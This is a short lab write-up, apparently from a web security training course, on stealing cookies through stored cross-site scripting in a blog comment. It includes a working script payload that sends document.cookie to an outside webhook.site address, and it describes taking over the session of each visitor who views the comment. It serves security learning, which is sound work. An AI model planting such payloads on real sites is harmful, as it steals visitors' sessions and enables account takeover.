## Lab 22 : Exploiting cross-site scripting to steal cookies

For this lab a collaborator is needed, but burp professional is needed to solve the lab.  
As I don't have, I'll only test to steal my cookie.

For this we'll use `webhook.site` , it's free for testing. We'll give our temporary domain link to a comment of a blog post. After sending we can see our lab cookie got reflected in the site `https://webhook.site/#!/view/a48eedfc-...`, whoever visits that blog ,our domain link will automatically trigger and we can get there cookie.

For doing this we'll send a payload in comment box:

```html
<script>
fetch('https://webhook.site/a48eedfc-xxxxx', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```

<img width="1920" height="822" alt="payload-pic" src="https://github.com/user-attachments/assets/25d6b125-e6c3-4f12-aab6-1d2380900d72" />


After giving the name,email ,click post comment.  
Then in our webhook site ,we can see our lab cookie, not the victim's .As for it we need collaborator, as burp doesn't authorize to solve lab with other domain. 

<img width="1916" height="816" alt="webhook-pic" src="https://github.com/user-attachments/assets/330be7c6-c210-431e-b5a9-6230c3b99604" />

If I had collaborator , I'd have got another cookie which would be burp's bot. Then after entering that session we could have solved the lab.

